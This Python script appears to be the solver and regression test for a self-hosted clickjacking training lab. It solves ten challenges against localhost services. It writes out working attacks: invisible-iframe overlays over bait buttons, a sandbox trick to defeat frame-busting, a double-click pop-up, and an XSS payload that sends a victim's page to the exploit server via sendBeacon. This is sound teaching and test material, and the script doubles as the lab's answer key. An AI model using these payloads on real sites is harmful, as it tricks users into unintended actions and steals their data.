#!/usr/bin/env python3
"""Solves every challenge of the Clickjacking lab the intended way, over HTTP only.

    python3 labs/clickjacking/tests/solve.py                 # all ten
    python3 labs/clickjacking/tests/solve.py confirm double  # only these

Every attack needs somebody else's hand on the mouse: the solver stores a page on the exploit
server and the lab's own visitors open it in a real browser and press what it tells them to.
It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import html
import os
import re
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "clickjacking"
APP = os.environ.get("CLICKJACKING_APP_URL", "http://127.0.0.1:8480")
EXPLOIT = os.environ.get("CLICKJACKING_EXPLOIT_URL", "http://localhost:8481")
BOX = os.environ.get("CLICKJACKING_BOX_URL", "http://127.0.0.1:8482")
URLS = [APP, EXPLOIT, BOX]

PASSWORD = "Tuesday-2026x"
JSON = {"Accept": "application/json"}
server = Client(EXPLOIT)
pages = 0

# The middle of each button inside its page, in pixels from the top left corner. Quorum is laid
# out in fixed pixels from the left edge, so these are the same in any window and in any frame.
LEND, SHARE, LIST, STEWARD = (317, 282), (314, 282), (322, 363), (326, 282)
APPROVE, PAY, MOBILE, ADMIT, CONFIRM, POST = (302, 282), (638, 362), (104, 282), (292, 282), (300, 282), (97, 465)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def resident():
    """A browser signed in to Quorum as a resident of ours, and the name it goes by."""
    name = "solver%05x" % (int(time.time() * 1000) & 0xFFFFF)
    browser = Client(APP)
    need("My membership" in browser.post("/join", {"username": name, "password": PASSWORD}).text, "could not join Quorum")
    return browser, name


def form_token(browser, path):
    found = re.search(r'name="token" value="([0-9a-f]{64})"', browser.get(path).text)
    need(found, "no form token on %s" % path)
    return found.group(1)


def store(body, path=None):
    """Stores a page on the exploit server and returns its path."""
    global pages
    if path is None:
        pages += 1
        path = "/p%d" % pages
    saved = server.post("/_/save", {"path": path, "body": body, "headers": "Content-Type: text/html; charset=utf-8"}, headers=JSON).json()
    need(saved.get("ok"), "the page was not stored: %r" % saved)
    return path


def visit(victim, body):
    """Stores a page, sends somebody to it and waits until they have left."""
    path = store(body)
    sent = server.post("/_/deliver", {"victim": victim, "path": path}, headers=JSON).json()
    need(sent.get("ok"), "could not send %s: %r" % (victim, sent))
    deadline = time.monotonic() + 70
    while time.monotonic() < deadline:
        for row in server.get("/_/state.json").json()["deliveries"]:
            if row["job"] == sent["job"] and row["status"] not in ("queued", "visiting"):
                return row["status"]
        time.sleep(0.6)
    raise AssertionError("%s never came back from %s" % (victim, path))


def overlay(address, spots, frame=""):
    """The page of the victim's site, invisible, over buttons of mine. `spots` are (label, x, y)."""
    bait = "".join('<button style="left:%dpx;top:%dpx">%s</button>' % (x, y, label) for label, x, y in spots)
    return ("<!doctype html><title>You have won</title><style>body{margin:0}"
            "iframe{position:absolute;left:0;top:0;width:900px;height:600px;border:0;opacity:0;z-index:2}"
            "button{position:absolute;transform:translate(-50%%,-50%%);z-index:1}</style>"
            "<h1 style=\"margin:20px\">Your parcel is waiting</h1>%s<iframe %s src=\"%s\" scrolling=\"no\"></iframe>"
            % (bait, frame, html.escape(address)))


# 1 ---------------------------------------------------------------------------------------
def overlay_():
    """Nothing stops the page from being framed. The caretaker presses my button and lends me the key."""
    me, name = resident()
    visit("hollis", overlay(APP + "/keys/lend?to=" + name, [("Click me", *LEND)]))
    return one_flag(me.get("/me").text, "my membership")


# 2 ---------------------------------------------------------------------------------------
def header():
    """X-Frame-Options: ALLOW-FROM is a value browsers gave up on. They read it and carry on."""
    me, name = resident()
    reply = me.get("/minutes/share?with=" + name)
    need(reply.headers.get("X-Frame-Options", "").startswith("ALLOW-FROM"), "the minutes should carry their old header")
    visit("maren", overlay(APP + "/minutes/share?with=" + name, [("Click me", *SHARE)]))
    return one_flag(me.get("/minutes").text, "the closed minutes")


# 3 ---------------------------------------------------------------------------------------
def prefill():
    """The form wants an address typed in. The address in the link fills it; the editor only has to press."""
    me, name = resident()
    address = "%s@quorum.test" % name
    visit("odalys", overlay(APP + "/bulletin/list?add=" + urllib.parse.quote(address), [("Click me", *LIST)]))
    return one_flag(me.get("/mail").text, "my mailbox")


# 4 ---------------------------------------------------------------------------------------
def buster():
    """The page empties itself when it is framed. A frame that runs no scripts keeps it whole, and the form still works."""
    me, name = resident()
    visit("ingrid", overlay(APP + "/committee/roles?member=" + name, [("Click me", *STEWARD)], 'sandbox="allow-forms allow-same-origin"'))
    return one_flag(me.get("/me").text, "my membership")


# 5 ---------------------------------------------------------------------------------------
def confirm():
    """Two presses, in two places: the second button is not where the first one was."""
    me, name = resident()
    me.post("/claims", {"token": form_token(me, "/claims"), "what": "Bunting for the fair", "amount": "35"})
    claim = re.search(r"<tr><td>(\d+)</td><td>Bunting", me.get("/claims").text)
    need(claim, "the claim was not filed")
    visit("bartek", overlay(APP + "/claims/approve?id=" + claim.group(1), [("Click me first", *APPROVE), ("Click me next", *PAY)]))
    return one_flag(me.get("/claims").text, "my claims")


# 6 ---------------------------------------------------------------------------------------
def routes():
    """The address book refuses frames. Its mobile version is the same form without the headers."""
    me, name = resident()
    guarded = me.get("/address-book/share?with=" + name)
    need(guarded.headers.get("X-Frame-Options") == "DENY" and "frame-ancestors" in guarded.headers.get("Content-Security-Policy", ""),
         "the address book should refuse frames")
    mobile = me.get("/m/address-book/share?with=" + name)
    need(not mobile.headers.get("X-Frame-Options") and not mobile.headers.get("Content-Security-Policy"), "the mobile version should say nothing about frames")
    visit("corin", overlay(APP + "/m/address-book/share?with=" + name, [("Click me", *MOBILE)]))
    return one_flag(me.get("/address-book").text, "the address book")


# 7 ---------------------------------------------------------------------------------------
def anywhere():
    """Wren clicks wherever she likes. The button is blown up until wherever is the button."""
    me, name = resident()
    me.post("/bookings", {"token": form_token(me, "/bookings"), "day": "Saturday 14 February"})
    booking = re.search(r"<tr><td>(\d+)</td><td>Saturday 14 February", me.get("/bookings").text)
    need(booking, "the booking was not made")
    x, y = APPROVE
    page = ("<!doctype html><title>One moment</title><style>html,body{margin:0;height:100%%;overflow:hidden}"
            "iframe{position:fixed;left:0;top:0;width:900px;height:600px;border:0;opacity:0;transform-origin:0 0;"
            "transform:translate(calc(50vw - %dpx),calc(50vh - %dpx)) scale(30)}</style>"
            "<h1 style=\"margin:20px\">Tap anywhere to see the photos of the fair</h1>"
            "<iframe src=\"%s\" scrolling=\"no\"></iframe>" % (30 * x, 30 * y, html.escape(APP + "/bookings/approve?id=" + booking.group(1))))
    visit("wren", page)
    return one_flag(me.get("/bookings").text, "my bookings")


# 8 ---------------------------------------------------------------------------------------
def sameorigin():
    """The office may only be framed by Quorum, and its cookie stays at home. A notice is a page of Quorum that I write."""
    me, name = resident()
    guarded = me.get("/office/observers?add=" + name)
    need(guarded.headers.get("X-Frame-Options") == "SAMEORIGIN", "the office should only allow frames of its own site")
    notice = ("<style>.f{position:fixed;left:0;top:0;width:900px;height:600px;border:0;opacity:0;z-index:20}"
              ".b{position:fixed;left:%dpx;top:%dpx;transform:translate(-50%%,-50%%);z-index:10}</style>"
              "<p>Lost: one tabby cat, answers to Biscuit.</p><button class=\"b\">Click me</button>"
              "<iframe class=\"f\" src=\"/office/observers?add=%s\" scrolling=\"no\"></iframe>" % (*ADMIT, name))
    pinned = me.post("/notices/new", {"token": form_token(me, "/notices/new"), "title": "Lost cat", "html": notice})
    need(re.search(r"/notices/\d+$", pinned.url), "the notice was not pinned")
    visit("tamsin", "<!doctype html><script>location = %r</script>" % pinned.url)
    return one_flag(me.get("/me").text, "my membership")


# 9 ---------------------------------------------------------------------------------------
def script():
    """The box thanks you by name with innerHTML when its button is pressed. The name is in the link, and Jory presses."""
    need(Client(BOX).get("/mine").url.endswith("/enter"), "the slips should want a name")
    steal = "<img src=x onerror=\"fetch('/mine').then(r=>r.text()).then(t=>navigator.sendBeacon('%s/slips',t))\">" % EXPLOIT
    server.post("/_/clear", headers=JSON)
    visit("jory", overlay(BOX + "/?" + urllib.parse.urlencode({"name": steal, "message": "More benches"}), [("Click me", *POST)]))
    for hit in server.get("/_/state.json").json()["hits"]:
        if hit["uri"].startswith("/slips") and FLAG_RE.search(hit.get("body") or ""):
            return one_flag(hit["body"], "Jory's slips")
    raise AssertionError("Jory's slips never arrived")


# 10 --------------------------------------------------------------------------------------
def double():
    """No frame at all. A small window of mine sits over the real button; the first click of a double click closes it."""
    me, name = resident()
    guarded = me.get("/office/delegate?to=" + name)
    need(guarded.headers.get("X-Frame-Options") == "DENY", "naming a delegate should refuse every frame")
    x, y = CONFIRM
    store("<!doctype html><title>Confirm</title><style>body{margin:0}button{width:100%;height:100vh;font-size:20px}</style>"
          "<button onmousedown=\"window.close()\">Click twice, quickly, to confirm</button>", "/two")
    first = ("<!doctype html><title>Your ballot paper</title><h1>Your ballot paper is ready</h1>"
             "<button onclick=\"go()\">Click to open it</button><script>"
             "function go() {"
             "  var left = screenX + (outerWidth - innerWidth) / 2 + %d - 150;"
             "  var top = screenY + (outerHeight - innerHeight) + %d - 100 - 60;"   # 60: the bars of the pop-up
             "  open('/two', 'w', 'width=300,height=200,left=' + left + ',top=' + top);"
             "  location = %r;"
             "}</script>" % (x, y, APP + "/office/delegate?to=" + name))
    visit("ilya", first)
    return one_flag(me.get("/me").text, "my membership")


CHALLENGES = [
    ("overlay", overlay_), ("header", header), ("prefill", prefill), ("buster", buster), ("confirm", confirm),
    ("routes", routes), ("anywhere", anywhere), ("sameorigin", sameorigin), ("script", script), ("double", double),
]


def isolation():
    """What must not work: each page gives way to its own trick only, and nobody presses what they are not told to."""
    problems = []
    me, name = resident()

    def check(condition, message):
        if not condition:
            problems.append(message)

    # the forms: a token, and the right office
    token = form_token(me, "/keys/lend?to=" + name)
    for path, data in (("/keys/lend", {"to": name}), ("/minutes/share", {"with": name}), ("/bulletin/list", {"address": name + "@quorum.test"}),
                       ("/committee/roles", {"member": name}), ("/office/observers", {"add": name}), ("/office/delegate", {"to": name})):
        check(me.post(path, data).status == 403, "%s takes a form without its token" % path)
        check(me.post(path, {**data, "token": token}).status == 403, "%s can be pressed by any resident" % path)
    check(not FLAG_RE.search(me.get("/me").text + me.get("/minutes").text + me.get("/mail").text + me.get("/address-book").text), "a flag is on a page of a new resident")
    for path in ("/m/office/delegate?to=" + name, "/m/office/observers?add=" + name, "/m/keys/lend?to=" + name):
        check(me.get(path).status == 404, "%s exists" % path)
    check("script-src 'none'" in me.get("/notices/1").headers.get("Content-Security-Policy", ""), "a notice may run scripts")
    check(Client(APP).get("/visit?as=hollis&pass=" + "0" * 64).status == 403, "the committee's door opens without its key")
    check(Client(BOX).get("/visit?as=jory&pass=" + "0" * 64).status == 403, "the box's door opens without its key")

    # the people: what each of them does not do
    me.post("/claims", {"token": form_token(me, "/claims"), "what": "Tea urn", "amount": "20"})
    me.post("/bookings", {"token": form_token(me, "/bookings"), "day": "Sunday 15 February"})
    claim = re.search(r"<tr><td>(\d+)</td><td>Tea urn", me.get("/claims").text).group(1)
    booking = re.search(r"<tr><td>(\d+)</td><td>Sunday 15 February", me.get("/bookings").text).group(1)
    bare = "<!doctype html><style>body{margin:0}iframe{position:absolute;left:0;top:0;width:900px;height:600px;border:0;opacity:0;z-index:2}" \
           "button{position:absolute;left:%dpx;top:%dpx;transform:translate(-50%%,-50%%)}</style><button>Win a prize</button>" \
           "<iframe src=\"%s\"></iframe>" % (*LEND, APP + "/keys/lend?to=" + name)
    visit("hollis", bare)                                                                        # a button that does not say Click
    visit("ingrid", overlay(APP + "/committee/roles?member=" + name, [("Click me", *STEWARD)]))     # the page empties itself
    visit("bartek", overlay(APP + "/claims/approve?id=" + claim, [("Click me", *APPROVE)]))         # one press is not two
    visit("corin", overlay(APP + "/address-book/share?with=" + name, [("Click me", *MOBILE), ("Click me too", 300, 282)]))  # refuses frames
    visit("tamsin", overlay(APP + "/office/observers?add=" + name, [("Click me", *ADMIT)]))        # another site may not frame the office
    visit("ilya", overlay(APP + "/office/delegate?to=" + name, [("Click me", *CONFIRM)]))           # no frame at all
    left = visit("wren", "<!doctype html><script>location = %r</script>" % (APP + "/bookings/approve?id=" + booking))  # she stays on my page or leaves
    check(left == "left", "Wren follows a page that sends her elsewhere (%s)" % left)
    mine = me.get("/me").text
    check("What you hold" in mine and "Nothing yet" in mine, "one of the visitors pressed something they should not have")
    check("Paid" not in me.get("/claims").text, "the treasurer paid after one press")
    check("Approved" not in me.get("/bookings").text, "Wren approved a booking outside my page")
    check("corin" not in me.get("/address-book").text, "the address book was shared through a frame it refuses")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
